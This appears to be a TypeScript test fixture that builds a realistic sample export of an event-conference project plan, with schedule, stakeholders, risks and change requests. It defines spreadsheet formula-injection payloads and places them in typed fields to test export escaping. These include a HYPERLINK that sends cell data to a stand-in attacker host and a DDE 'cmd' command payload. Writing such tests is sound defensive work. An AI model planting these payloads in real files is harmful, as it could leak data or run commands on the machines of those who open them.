import { isLevelOfEffort } from "@/lib/plan/standard";
import { templatePlan } from "@/lib/plan/templates";
import type { Plan } from "@/lib/plan/types";
import {
  addCalendarDays,
  createCalendar,
  nextWorkingDay,
  schedulePlan,
  workingDaysInclusive,
  type SchedActivity,
} from "@/lib/scheduler";
import { decisionFacts, type ExportChange, type ExportModel } from "@/lib/exports/model";
import { riskLevel, LEVEL_LABELS } from "@/lib/risks/model";

/** Values a malicious (or careless) person could type: each starts with a character that makes a spreadsheet run a formula. */
export const DANGEROUS = {
  equals: '=HYPERLINK("http://evil.example/?x="&A1,"click")',
  plus: "+SUM(1,1)",
  minus: "-2+3+cmd|' /C calc'!A0",
  at: "@SUM(1+1)",
  tab: "\t=1+1",
  cr: "\r=1+1",
} as const;

/** A template plan with ids that look like database ids. */
export function withRealIds(p: Plan): Plan {
  const id = new Map<string, string>();
  const of = (x: string) => {
    if (!id.has(x)) id.set(x, `c${id.size}`);
    return id.get(x)!;
  };
  return {
    workstreams: p.workstreams.map((w) => ({ ...w, id: of(w.id) })),
    activities: p.activities.map((a) => ({
      ...a,
      id: of(a.id),
      workstreamId: of(a.workstreamId),
      parentId: a.parentId ? of(a.parentId) : null,
      dependencies: a.dependencies.map((d) => ({ ...d, predecessorId: of(d.predecessorId) })),
    })),
  };
}

export const SAMPLE_START = "2027-03-07";
export const SAMPLE_HOLIDAY = "2027-04-01";
export const SAMPLE_WEEKEND = [5, 6];

/**
 * A realistic export model without a database: the built-in event plan, scheduled by the real engine on a
 * Friday+Saturday weekend with one holiday, baselined as version 2, with stakeholders, a RACI, risks, a
 * communication plan and four change requests (approved, rejected, withdrawn, pending).
 * With `evil`, text fields that people can type carry the formula-injection payloads above.
 */
export function sampleModel(opts: { evil?: boolean } = {}): ExportModel {
  const plan = withRealIds(templatePlan("EVENT_CONFERENCE"));
  const cal = createCalendar({ weekendDays: SAMPLE_WEEKEND, holidays: [SAMPLE_HOLIDAY] });
  const sched = schedulePlan(
    plan.activities.map((a): SchedActivity => ({
      id: a.id,
      parentId: a.parentId,
      name: a.name,
      wbsCode: a.wbsCode,
      workstreamId: a.workstreamId,
      durationO: a.durationO,
      durationM: a.durationM,
      durationP: a.durationP,
      isMilestone: a.isMilestone,
      isGate: a.isGate,
      protected: !!a.standardKey,
      dependencies: a.dependencies.map((d) => ({ ...d })),
    })),
    { calendar: cal, startDay: SAMPLE_START, basis: "MOST_LIKELY" }
  );
  const parents = new Set(plan.activities.map((a) => a.parentId).filter(Boolean));
  const wsName = new Map(plan.workstreams.map((w) => [w.id, w.name]));
  const code = new Map(plan.activities.map((a) => [a.id, a.wbsCode]));
  const firstTask = plan.activities.find((a) => !a.isMilestone && !parents.has(a.id))!;
  const gates = plan.activities.filter((a) => a.isGate);

  const activities = plan.activities.map((a, i) => {
    const s = sched.byId[a.id];
    const kind = parents.has(a.id)
      ? ("summary" as const)
      : a.isGate
        ? ("gate" as const)
        : a.isMilestone
          ? ("milestone" as const)
          : ("task" as const);
    const evilName = opts.evil && a.id === firstTask.id;
    return {
      id: a.id,
      code: a.wbsCode,
      name: evilName ? DANGEROUS.equals : a.name,
      workstreamId: a.workstreamId,
      workstreamName: wsName.get(a.workstreamId) ?? "",
      depth: Math.max(1, a.wbsCode.split(".").length - 1),
      parentId: a.parentId,
      description: a.description,
      deliverable: a.deliverable,
      kind,
      levelOfEffort: isLevelOfEffort(a),
      isLeaf: !parents.has(a.id),
      status: i % 7 === 0 ? "DONE" : "NOT_STARTED",
      percentComplete: i % 7 === 0 ? 100 : 0,
      durationDays:
        kind === "milestone" || kind === "gate" ? 0 : workingDaysInclusive(cal, s.start, s.finish),
      plannedStart: s.start,
      plannedFinish: s.finish,
      forecastStart: s.start,
      forecastFinish: s.finish,
      baselineStart: s.start,
      baselineFinish: s.finish,
      actualStart: i % 7 === 0 ? s.start : null,
      actualFinish: i % 7 === 0 ? s.finish : null,
      isCritical: s.isCritical,
      startNoEarlierThan: a.id === firstTask.id ? "2027-03-14" : null,
      eventDay: null,
      fixedDate: null,
      ownerRole: a.ownerRole,
      assignee: a.id === firstTask.id ? "Dana Reyes" : "",
      approver: a.isGate ? "Project Sponsor" : "",
      predecessors: a.dependencies.map((d) => ({
        id: d.predecessorId,
        code: code.get(d.predecessorId) ?? "",
        type: d.type,
        lagDays: d.lagDays,
      })),
    };
  });

  const stakeholders = [
    { id: "s1", name: "Project Sponsor", power: 5, interest: 5, quadrant: "MANAGE_CLOSELY" },
    { id: "s2", name: "Project Manager", power: 4, interest: 5, quadrant: "MANAGE_CLOSELY" },
    {
      id: "s3",
      name: opts.evil ? DANGEROUS.at : "Venue Manager",
      power: 3,
      interest: 4,
      quadrant: "KEEP_INFORMED",
    },
  ].map((s) => ({
    ...s,
    roleTitle: "Role",
    isExternal: s.id === "s3",
    attitude: "SUPPORTER",
    concerns: opts.evil ? DANGEROUS.plus : "Budget and dates",
    engagementStrategy: "Weekly update",
    contactEmail: "",
  }));

  const leaves = plan.activities.filter((a) => !parents.has(a.id));
  const letters: Record<string, "R" | "A" | "C" | "I"> = {};
  for (const a of leaves) {
    letters[`${a.id}|s2`] = "R";
    letters[`${a.id}|s1`] = "A";
    if (a.isGate) letters[`${a.id}|s3`] = "I";
  }

  const mkRisk = (
    i: number,
    title: string,
    l: number,
    im: number,
    owner: string,
    status: string
  ) => {
    const score = l * im;
    const level = riskLevel(score);
    return {
      id: `r${i}`,
      title: opts.evil && i === 1 ? DANGEROUS.minus : title,
      description: "Description",
      category: "Schedule",
      cause: "Cause",
      likelihood: l,
      impact: im,
      score,
      level,
      levelLabel: LEVEL_LABELS[level],
      strategy: "Mitigate",
      mitigationActions: opts.evil && i === 1 ? DANGEROUS.cr : "Mitigation",
      ownerRole: owner,
      status,
      trigger: "Trigger",
      workstream: "",
    };
  };
  const risks = [
    mkRisk(1, "Venue double-booked", 4, 5, "", "Open"),
    mkRisk(2, "Speaker cancels", 3, 4, "Project Manager", "Mitigating"),
    mkRisk(3, "Printing delay", 2, 2, "Project Manager", "Open"),
  ];

  const mkChange = (n: number, status: ExportChange["status"], title: string): ExportChange => ({
    number: n,
    title: opts.evil && n === 1 ? DANGEROUS.equals : title,
    status,
    reason: opts.evil && n === 1 ? DANGEROUS.tab : "The client asked for it.",
    raisedBy: "Pat PM",
    raisedAt: "2027-04-02T09:30:00.000Z",
    decidedBy: status === "PENDING" ? "" : "Sam Sponsor",
    decidedAt: status === "PENDING" ? "" : "2027-04-05T10:00:00.000Z",
    decisionComment: status === "REJECTED" ? "Out of budget." : "",
    resultingVersion: status === "APPROVED" ? 2 : null,
    baseVersion: 1,
    finishBefore: sched.finishDay,
    finishAfter: sched.finishDay,
    finishShiftWorkingDays: status === "APPROVED" ? 3 : -2,
    selfApproved: false,
    selfApprovalReason: "",
    acknowledgementReason: "",
    summary: [`Add activity "Extra rehearsal" (${n}.1)`, "Remove link: A no longer waits for B"],
    activitiesAdded: 1,
    activitiesRemoved: 0,
    stakeholdersChanged: n === 1 ? 1 : 0,
    raciChanges: n === 1 ? 2 : 0,
  });
  const changes = [
    mkChange(1, "APPROVED", "Add a dress rehearsal"),
    mkChange(2, "REJECTED", "Add a gala dinner"),
    mkChange(3, "WITHDRAWN", "Add a photo booth"),
    mkChange(4, "PENDING", "Add a sponsor briefing"),
  ];

  const workstreams = plan.workstreams.map((w) => ({
    id: w.id,
    name: w.name,
    description: w.description,
    percentComplete: 10,
    start: SAMPLE_START,
    finish: sched.finishDay,
  }));

  const tailStart = nextWorkingDay(cal, addCalendarDays(sched.finishDay, 1));
  const tail = { start: tailStart, finish: nextWorkingDay(cal, addCalendarDays(tailStart, 1)) };
  const tailBuffer = {
    pct: 10,
    of: "preparation path" as const,
    totalDays: 5,
    // What a baseline's own buffer says: nothing is "left" of a snapshot.
    leftDays: null as number | null,
    noRoomDays: 2,
    // A reserve in front of Go-Live Approval that the event left room for only in part: three days are held there and
    // two are carried at the end (the one shape in which the two add up; see `contingencySetAside`).
    beforeGates: [{ name: "Go-Live Approval", days: 3 }],
    heldBefore: null,
    tailDays: 2,
    tailWithinGates: false,
    tailStart: tail.start,
    tailFinish: tail.finish,
    lastActivityFinish: sched.finishDay,
    projectedFinish: tail.finish,
  };
  const model: ExportModel = {
    meta: {
      projectId: "p1",
      projectName: "Annual Conference 2027",
      description: "A two-day company conference for 300 employees.",
      projectType: "Event conference",
      status: "EXECUTING",
      statusLabel: "Executing",
      organizationName: "Acme Events",
      logoDataUrl: null,
      exportDate: "2027-04-12",
      baselineVersion: 2,
      baselineCreatedAt: "2027-04-05T10:00:00.000Z",
      currency: "USD",
      budgetAmount: 250000,
      scale: "Medium",
      pmPosition: "Project Manager",
      projectManager: "Priya Manager",
      constraints: "Venue must be available on the event dates.",
      deliverables: "A two-day conference with registration and an agenda.",
      startDate: SAMPLE_START,
      eventLabel: "Event",
      // Thursday to Saturday: the weekend days are event days (the calendar's weekend is Friday and Saturday).
      eventStart: "2027-05-20",
      eventFinish: "2027-05-22",
      eventDayCount: 3,
      eventFlexible: false,
      dateMode: "event" as const,
      // The schedule ends on the last activity; two working days of contingency are carried after it, as in a real plan.
      requestedFinish: tail.finish,
      // The project is baselined and tracked: of the five days of contingency the fixed date leaves room for three.
      buffer: { ...tailBuffer, leftDays: 3 },
      baselineBuffer: tailBuffer,
      forecastFinish: tail.finish,
      baselineFinish: tail.finish,
      finishVarianceDays: 0,
      lateByDays: null,
      eventAtRiskDays: 0,
      preparation: { neededDays: 58, neededWithContingencyDays: 64, availableDays: 66 },
      rag: "AMBER",
      ragReasons: ["Schedule performance is 0.90 (below 0.95)."],
      spi: 0.9,
      overallPercent: 12,
    },
    calendar: { weekendDays: SAMPLE_WEEKEND, holidays: [SAMPLE_HOLIDAY] },
    workstreams,
    activities,
    stakeholders,
    raci: {
      activities: leaves.map((a) => ({
        id: a.id,
        code: a.wbsCode,
        name: a.name,
        isGate: a.isGate,
      })),
      stakeholders: stakeholders.map((s) => ({ id: s.id, name: s.name })),
      letters,
    },
    risks,
    comms: [
      {
        audience: opts.evil ? DANGEROUS.tab : "Steering Committee",
        stakeholder: "Project Sponsor",
        informationNeeded: "Status",
        format: "Report",
        frequency: "Weekly",
        channel: "Email",
        ownerRole: "Project Manager",
        isRecurringMeeting: false,
      },
      {
        audience: "Team",
        stakeholder: "",
        informationNeeded: "Plan",
        format: "Stand-up",
        frequency: "Daily",
        channel: "Teams",
        ownerRole: "Project Manager",
        isRecurringMeeting: true,
      },
    ],
    changes,
    baselines: [
      {
        version: 2,
        createdAt: "2027-04-05T10:00:00.000Z",
        createdByName: "Sam Sponsor",
        reason: "Change request #1: Add a dress rehearsal",
        acknowledgement: null,
        projectedFinish: tail.finish,
        requestedFinish: tail.finish,
        event: null,
        activityCount: activities.length + 1,
      },
      {
        version: 1,
        createdAt: "2027-03-01T08:00:00.000Z",
        createdByName: "Pat PM",
        reason: null,
        acknowledgement: null,
        projectedFinish: tail.finish,
        requestedFinish: tail.finish,
        event: null,
        activityCount: activities.length,
      },
    ],
    upcomingMilestones: gates.slice(0, 3).map((g) => ({
      code: g.wbsCode,
      name: g.name,
      kind: "gate",
      date: sched.byId[g.id].finish,
      status: "NOT_STARTED",
    })),
    overdueCount: 0,
    decisions: [],
  };
  model.decisions = decisionFacts({
    today: model.meta.exportDate,
    changes,
    readiness: { blockers: [] },
    risks: risks.map((r) => ({ ...r, status: r.status.toUpperCase() })),
    activities,
  });
  return model;
}

/**
 * The sample model with an event on Thursday and Friday (the calendar's weekend is Friday and Saturday): the plan's
 * "Execute Day 1" and "Execute Day 2" are fixed to their own days, the second on a weekend day.
 */
export function sampleModelWithEventDays(): ExportModel {
  const m = sampleModel();
  // The plan's own Execute Day 1 and 2 (the event template has them), held to Thursday and Friday: the second is a weekend day.
  const days = [
    [1, "2027-05-20"],
    [2, "2027-05-21"],
  ] as const;
  for (const [n, d] of days) {
    const t = m.activities.find((a) => a.name === `Execute Day ${n}`)!;
    t.eventDay = n;
    t.fixedDate = d;
    t.plannedStart = d;
    t.plannedFinish = d;
    t.durationDays = 1;
  }
  m.meta.eventStart = "2027-05-20";
  m.meta.eventFinish = "2027-05-21";
  m.meta.eventDayCount = 2;
  return m;
}
